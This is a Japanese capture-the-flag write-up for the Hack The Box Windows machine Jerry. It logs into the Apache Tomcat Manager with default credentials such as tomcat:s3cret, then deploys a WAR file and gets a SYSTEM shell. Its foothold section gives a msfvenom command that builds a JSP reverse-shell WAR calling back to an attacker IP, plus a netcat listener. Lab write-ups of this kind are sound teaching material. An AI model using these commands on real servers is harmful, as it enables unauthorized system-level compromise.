# Jerry

| | |
|---|---|
| OS | Windows |
| Difficulty | Easy |
| 攻略日 | 2022-01-12 |
| 主要テクニック | Tomcat Manager の弱い認証情報 / WAR ファイルデプロイによる RCE (SYSTEM) |

## Summary

8080番で Apache Tomcat が動作しており、Manager アプリに弱い（デフォルト）認証情報でログインできる。JSPリバースシェルを WAR としてパッケージしてデプロイし、アクセスするとその場で `nt authority\system` としてシェルが取れる。Tomcat はサービスが SYSTEM 権限で動くことが多いため、Foothold = 即 SYSTEM で権限昇格は不要。

## Recon

### nmap

```
$ sudo nmap -sS -p- 10.10.10.95
PORT     STATE SERVICE
8080/tcp open  http-proxy
```

開いているのは 8080 のみ。Apache Tomcat。

![](../img/Jerry_01.png)
![](../img/Jerry_02.png)

### Tomcat Manager

8080 の Tomcat Manager (`/manager/html`) に、Tomcat のよく知られたデフォルト認証情報でログインできる。

> 補足: Jerry は Tomcat Manager のデフォルト/弱い認証情報がそのまま有効になっている。Tomcat は `tomcat-users.xml` に管理者アカウントを平文で持ち、デフォルト構成だと `tomcat:s3cret` などの既知ペアで入れることがある。Manager に入れれば、任意のWebアプリ（WAR）をアップロード・実行できる。

## Foothold

### WAR ペイロードの作成

msfvenom で JSP リバースシェルを WAR 形式で生成する。

```
$ msfvenom -p java/jsp_shell_reverse_tcp LHOST=10.10.16.4 LPORT=4444 -f war > shell.war
```

![](../img/Jerry_04.png)

### デプロイと実行

Manager の「WAR file to deploy」からアップロードしてデプロイ。アプリ一覧に追加された `/shell` にアクセスすると、JSPが実行されリバースシェルが飛ぶ。

![](../img/Jerry_05.png)
![](../img/Jerry_07.png)

```
$ sudo nc -lnvp 4444
Microsoft Windows [Version 6.3.9600]
whoami
nt authority\system
```

いきなり SYSTEM。

![](../img/Jerry_06.png)

> 補足: WAR (Web Application Archive) は JSP/サーブレットをまとめた zip。Tomcat にデプロイされると Web からアクセス可能になり、JSP内のコードがTomcatプロセスの権限で動く。Windows の Tomcat サービスは SYSTEM で動いていることが多いため、デプロイ権限の奪取がそのまま最高権限の取得になる。

user flag: `<REDACTED>`
root flag: `<REDACTED>`

> このマシンは Foothold と同時に SYSTEM を取得するため、別途の権限昇格工程はない。user.txt と root.txt は同じ階層（Administrator のデスクトップ）にまとめて置かれている。

## Lessons Learned

- Tomcat Manager を見たら、まずデフォルト/弱い認証情報を試す。入れれば WAR デプロイで即 RCE。
- Windows のサービス（Tomcat等）は SYSTEM 権限で動くことが多く、サービスへのコード実行＝最高権限になりうる。「Foothold = SYSTEM」のパターンを意識する。
- 管理コンソールの初期認証情報の放置は、単純だが実環境でも頻出の重大リスク。
